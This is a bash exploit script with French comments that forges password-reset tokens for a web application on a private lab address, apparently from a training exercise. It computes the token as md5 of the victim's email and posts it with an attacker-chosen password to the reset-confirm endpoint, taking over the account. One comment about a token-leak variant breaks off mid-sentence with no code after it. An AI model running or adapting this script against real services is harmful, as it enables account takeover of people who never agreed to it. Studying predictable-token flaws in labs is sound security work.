#!/usr/bin/env bash
APP="http://192.168.56.101:4942"

# --- Controle des arguments : email (1) + nouveau mot de passe (2) attendus
if [ "$#" -ne 2 ]; then
    echo "usage: bash script.sh <email> <nouveau_mot_de_passe>" >&2
    exit 1
fi

EMAIL="$1"
NEW_PASSWORD="$2"

# --- Faille "token previsible" : le token de reset vaut md5(email). On le FORGE
#     nous-memes, sans rien demander au serveur.
#     (printf '%s' = pas de saut de ligne a la fin, sinon le md5 serait faux)
TOKEN=$(printf '%s' "$EMAIL" | md5sum | cut -d' ' -f1)

# --- Variante faille "token fuite au client" : au lieu de le forger, on peut
echo "[*] Token obtenu : $TOKEN"

# --- Etape 2 : confirmer le changement avec email + token + nouveau mot de passe
curl -i -X POST "$APP/reset-password/confirm" \
  --data-urlencode "email=$EMAIL" \
  --data-urlencode "token=$TOKEN" \
  --data-urlencode "new_password=$NEW_PASSWORD"
